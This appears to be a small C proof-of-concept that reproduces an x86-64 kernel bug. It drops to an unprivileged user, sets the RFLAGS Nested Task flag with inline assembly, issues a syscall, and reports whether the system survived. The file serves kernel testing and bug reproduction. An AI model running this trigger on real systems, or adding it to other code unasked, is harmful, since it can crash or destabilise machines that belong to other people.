/* unprivileged: set RFLAGS.NT, then syscall */
#include <stdio.h>
#include <unistd.h>
int main(void){
  if(setgid(1000)||setuid(1000)) return 1;
  printf("nt-poc: uid %d setting NT and calling getpid\n",getuid()); fflush(stdout);
  long r;
  __asm__ volatile("pushf; orq $0x4000,(%%rsp); popf; mov $39,%%eax; syscall; pushf; andq $~0x4000,(%%rsp); popf":"=a"(r)::"rcx","r11","memory");
  printf("nt-poc: survived, getpid=%ld (not reproduced)\n",r);
  return 0;
}
